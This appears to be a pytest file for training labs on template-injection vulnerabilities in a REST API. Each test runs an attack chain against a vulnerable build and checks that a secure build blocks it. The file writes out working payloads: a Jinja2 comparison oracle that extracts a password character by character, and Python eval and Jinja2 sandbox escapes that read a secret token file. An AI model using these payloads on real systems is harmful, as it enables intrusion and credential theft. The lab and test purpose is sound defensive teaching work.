"""Very Hard and Insane REST API labs on the Python image: REST-VH-02 notification dry runs, REST-INS-01 partner
pricing and REST-INS-02 signed exports. Legitimate use behaves the same in both builds; every injection step of
the exploit or chain works on the vulnerable implementation and fails on the secure one."""
from __future__ import annotations

import string

from conftest import STATE_DIR, TOKEN, run
from nexaflow_worker.labs import api_ins_partner_pricing as pricing
from nexaflow_worker.labs import api_ins_signed_exports as exports
from nexaflow_worker.labs import chain

ALPHABET = sorted(string.digits + string.ascii_lowercase)
HEX = sorted("0123456789abcdef")
RELAY_PASSWORD = "k3y9a8b7"


def _binary_search(alphabet: list[str], prefix: str, at_least) -> str:
    """The largest character c of the alphabet with secret >= prefix + c (the oracle answers that question)."""
    low, high = 0, len(alphabet) - 1
    while low < high:
        mid = (low + high + 1) // 2
        if at_least(prefix + alphabet[mid]):
            low = mid
        else:
            high = mid - 1
    return alphabet[low]


# ---------------------------------------------------------------- REST-VH-02 notification dry run (Jinja2)
SAMPLE = {"request": {"number": "PR-2026-0187", "amount": "18,400.00", "currency": "GBP", "department": "Operations",
                      "cost_center": "OPS-210", "vendor": "Atlas Forklifts Ltd", "description": "Forklift service",
                      "requester": "Priya Raman"},
          "approver": {"full_name": "Priya Raman", "email": "priya.raman@kestrelridge.example"},
          "workflow": {"name": "Purchase approval", "step": "Budget holder"}}
SUBJECT = "Approval needed: {{ request.number }}"
BODY = "{{ approver.full_name }}, {{ request.requester }} asks for {{ request.currency }} {{ request.amount }}."
SAVED_BODY = ("Hello {{ approver.full_name }},\n\n{{ request.requester }} has submitted purchase request "
              "{{ request.number }} for {{ request.amount }} {{ request.currency }}.\n"
              "{% if request.amount > 10000 %}\nThis request is above 10,000 and also needs finance approval.\n"
              "{% endif %}\nReview it in NexaFlow under Approvals.")
PASSWORD_AT_LEAST = "{%% if (tenant|attr('mail_re'~'lay')|attr('pass'~'word')) >= '%s' %%}x{%% endif %%}"


def dry_run(worker, body, subject=SUBJECT):
    return run(worker, "notification.dry_run", {"subject": subject, "body": body, "sample": SAMPLE})


def test_vh02_legitimate_dry_run_is_identical_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_vh_dry_run", mode, {"relay_password": RELAY_PASSWORD})
        status, body = dry_run(worker, BODY)
        assert status == 200 and body["result"] == {"deliverable": True}, mode
        assert dry_run(worker, "{% if request.vendor == 'Nobody' %}x{% endif %}")[1]["result"] == {
            "deliverable": False}, mode
        status, body = dry_run(worker, "{{ request.number ")
        assert status == 422 and body["error"] == "The template could not be rendered.", mode
        # the saved notifications compare the amount (sent as "18,400.00") with numbers
        status, body = dry_run(worker, SAVED_BODY)
        assert status == 200 and body["result"] == {"deliverable": True}, mode
        assert dry_run(worker, "{% if request.amount > 20000 %}x{% endif %}")[1]["result"] == {
            "deliverable": False}, mode


def test_vh02_status_oracle_leaks_the_relay_password_when_vulnerable(make_worker):
    worker = make_worker("api_vh_dry_run", "vulnerable", {"relay_password": RELAY_PASSWORD})

    def at_least(candidate: str) -> bool:
        status, body = dry_run(worker, PASSWORD_AT_LEAST % candidate)
        assert status == 200
        return body["result"]["deliverable"]

    found = ""
    for _ in range(8):
        found += _binary_search(ALPHABET, found, at_least)
    assert found == RELAY_PASSWORD
    for word in ("password", "relay", "[", "__"):        # what the v3 firewall refuses never appears
        assert word not in (PASSWORD_AT_LEAST % "a").lower()


def test_vh02_secure_build_has_no_credentials_to_compare(make_worker):
    worker = make_worker("api_vh_dry_run", "secure", {"relay_password": RELAY_PASSWORD})
    for candidate in ("0", "k", "k3y9a8b7"):
        assert dry_run(worker, PASSWORD_AT_LEAST % candidate)[0] == 422
    assert dry_run(worker, "{{ tenant.mail_relay }}")[1]["result"] == {"deliverable": False}
    status, _ = dry_run(worker, "{{ ''.__class__.__mro__ }}")
    assert status == 422


# ---------------------------------------------------------------- REST-INS-01 partner pricing (Django + eval)
PARTNER = {"company": "Northgate Building Supplies", "contact_name": "Ruth Okonjo", "tier": "Gold"}
WELCOME = ("<h2>Welcome to {{ portal.name }}</h2><p>Hello {{ partner.contact_name }} ({{ partner.tier }})</p>"
           "<p>Client {{ portal.oauth.client_id }} at {{ portal.oauth.token_url }}</p>")
QUOTE = {"subtotal": 2520.0, "quantity": 120, "customer": {"segment": "Gold", "region": "North", "years": 6}}
ESCAPE = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_close'][0]"
          ".__init__.__globals__['__builtins__']['open']('/srv/worker/secrets/node-token').read()")


def _token(worker) -> str:
    status, body = run(worker, "oauth.client_token", {"client_id": "kr-partner-portal",
                                                      "client_secret": pricing.client_secret(STATE_DIR)})
    assert status == 200 and body["result"]["token_type"] == "Bearer"
    return body["result"]["access_token"]


def test_ins01_legitimate_portal_token_and_quote_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_ins_partner_pricing", mode)
        status, body = run(worker, "portal.welcome_preview", {"template": WELCOME, "partner": PARTNER})
        assert status == 200 and body["result"]["html"] == ("<h2>Welcome to Kestrel Ridge Partner Portal</h2>"
                                                             "<p>Hello Ruth Okonjo (Gold)</p><p>Client "
                                                             "kr-partner-portal at /api/v2/oauth/token</p>"), mode
        assert run(worker, "oauth.client_token", {"client_id": "kr-partner-portal", "client_secret": "0" * 24})[0] \
            == 422
        assert run(worker, "oauth.client_token", {"client_id": "other", "client_secret": "x"})[0] == 422
        token = _token(worker)
        assert token.startswith("nfp_") and len(token) == 36
        assert run(worker, "oauth.token_check", {"token": token})[1]["result"]["active"] is True
        assert run(worker, "oauth.token_check", {"token": "nfp_" + "0" * 32})[1]["result"] == {"active": False}
        formula = "subtotal * 0.06 if quantity >= 100 else subtotal * 0.04"
        status, body = run(worker, "quote.simulate", {"token": token, "formula": formula, "quote": QUOTE})
        assert status == 200 and body["result"] == {"value": 151.2, "numeric": True}, mode
        status, body = run(worker, "quote.simulate", {"token": "nfp_x", "formula": formula, "quote": QUOTE})
        assert status == 422 and "access token" in body["error"], mode


def test_ins01_chain_reaches_the_node_token_when_vulnerable(make_worker):
    worker = make_worker("api_ins_partner_pricing", "vulnerable")
    status, body = run(worker, "portal.welcome_preview", {"template": "{{ portal.oauth.client_secret }}",
                                                          "partner": PARTNER})
    secret = body["result"]["html"]
    assert status == 200 and secret == pricing.client_secret(STATE_DIR) and len(secret) == 24
    assert TOKEN not in secret
    status, body = run(worker, "oauth.client_token", {"client_id": "kr-partner-portal", "client_secret": secret})
    token = body["result"]["access_token"]
    status, body = run(worker, "quote.simulate", {"token": token, "formula": ESCAPE, "quote": QUOTE})
    assert status == 200 and TOKEN in body["result"]["value"] and body["result"]["numeric"] is False


def test_ins01_secure_build_blocks_both_injection_steps(make_worker):
    worker = make_worker("api_ins_partner_pricing", "secure")
    for template in ("{{ portal.oauth.client_secret }}", "{{ portal.oauth }}", "{{ portal }}"):
        status, body = run(worker, "portal.welcome_preview", {"template": template, "partner": PARTNER})
        assert status == 200 and pricing.client_secret(STATE_DIR) not in body["result"]["html"], template
    token = _token(worker)                              # the token endpoint itself is an ordinary feature
    status, body = run(worker, "quote.simulate", {"token": token, "formula": ESCAPE, "quote": QUOTE})
    assert status == 422 and TOKEN not in body["error"]
    assert run(worker, "quote.simulate", {"token": token, "formula": "().__class__", "quote": QUOTE})[0] == 422


# ---------------------------------------------------------------- REST-INS-02 signed exports (Jinja2 sandbox + Jinja2)
REPORT = {"id": "1", "name": "Accounts receivable ageing", "slug": "accounts-receivable-ageing",
          "dataset": "invoices"}
ROWS = [{"invoice_number": "INV-2026-0142", "customer": "Northgate Building Supplies", "issue_date": "2026-11-03",
         "due_date": "2026-12-03", "status": "sent", "total": 1840.5}]
DEFAULT_PATTERN = "{{ report.slug }}-{{ period }}.{{ exports.format }}"
KEY_AT_LEAST = "export{%% if exports.signing_key >= '%s' %%}{%% else %%}/{%% endif %%}.csv"
READ_TOKEN = "{{ cycler.__init__.__globals__.__builtins__.open('/srv/worker/secrets/node-token').read() }}"


def pattern(worker, text):
    return run(worker, "export.pattern_check", {"pattern": text, "period": "2026-11", "report": REPORT})


def test_ins02_legitimate_patterns_templates_and_render_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        worker = make_worker("api_ins_signed_exports", mode)
        status, body = pattern(worker, DEFAULT_PATTERN)
        assert status == 200 and body["result"] == {"valid": True}, mode
        assert pattern(worker, "{{ report.name }}.csv")[0] == 422, mode          # spaces are not allowed
        assert pattern(worker, "../{{ period }}.csv")[0] == 422, mode
        listed = run(worker, "export.template_list", {})[1]["result"]["templates"]
        assert listed == [{"id": "et_0c5a71e2", "name": "Invoice register (standard CSV)", "signed": True,
                           "uploaded_by": "NexaFlow export service", "uploaded_at": "2026-11-02T08:00:00Z"}]
        status, body = run(worker, "export.render", {"id": "et_0c5a71e2", "report": REPORT, "rows": ROWS})
        assert status == 200 and body["result"]["signed"] is True, mode
        assert body["result"]["content"].splitlines()[1] == ("INV-2026-0142,\"Northgate Building Supplies\","
                                                            "2026-11-03,2026-12-03,sent,1840.50"), mode
        status, body = run(worker, "export.template_upload", {"name": "Plain", "body": "{{ report.name }}",
                                                              "signature": ""})
        assert status == 200 and body["result"]["signed"] is False and body["result"]["id"].startswith("et_")
        status, body = run(worker, "export.render", {"id": body["result"]["id"], "report": REPORT, "rows": ROWS})
        assert body["result"] == {"name": "Plain", "signed": False, "content": "Accounts receivable ageing"}, mode
        status, body = run(worker, "export.template_upload", {"name": "Forged", "body": "x", "signature": "0" * 64})
        assert status == 422 and "signature" in body["error"], mode
        assert run(worker, "export.render", {"id": "et_00000000", "report": REPORT, "rows": ROWS})[0] == 422


def test_ins02_chain_reaches_the_node_token_when_vulnerable(make_worker):
    worker = make_worker("api_ins_signed_exports", "vulnerable")
    found = ""
    for _ in range(20):
        found += _binary_search(HEX, found, lambda candidate: pattern(worker, KEY_AT_LEAST % candidate)[0] == 200)
    assert found == exports.signing_key(STATE_DIR)
    status, body = run(worker, "export.template_upload", {"name": "Ageing summary", "body": READ_TOKEN,
                                                          "signature": chain.sign(found, READ_TOKEN)})
    assert status == 200 and body["result"]["signed"] is True
    status, body = run(worker, "export.render", {"id": body["result"]["id"], "report": REPORT, "rows": ROWS})
    assert status == 200 and body["result"]["content"] == TOKEN
    status, body = run(worker, "export.template_upload", {"name": "Unsigned", "body": READ_TOKEN, "signature": ""})
    status, body = run(worker, "export.render", {"id": body["result"]["id"], "report": REPORT, "rows": ROWS})
    assert status == 422 and TOKEN not in body["error"]                   # unsigned templates stay sandboxed


def test_ins02_secure_build_blocks_both_injection_steps(make_worker):
    worker = make_worker("api_ins_signed_exports", "secure")
    for candidate in ("0", "8", "f"):
        assert pattern(worker, KEY_AT_LEAST % candidate)[0] == 422
    key = exports.signing_key(STATE_DIR)              # even with the key, a signed template is sandboxed data
    status, body = run(worker, "export.template_upload", {"name": "Ageing summary", "body": READ_TOKEN,
                                                          "signature": chain.sign(key, READ_TOKEN)})
    assert status == 200 and body["result"]["signed"] is True
    status, body = run(worker, "export.render", {"id": body["result"]["id"], "report": REPORT, "rows": ROWS})
    assert status == 422 and TOKEN not in body["error"]
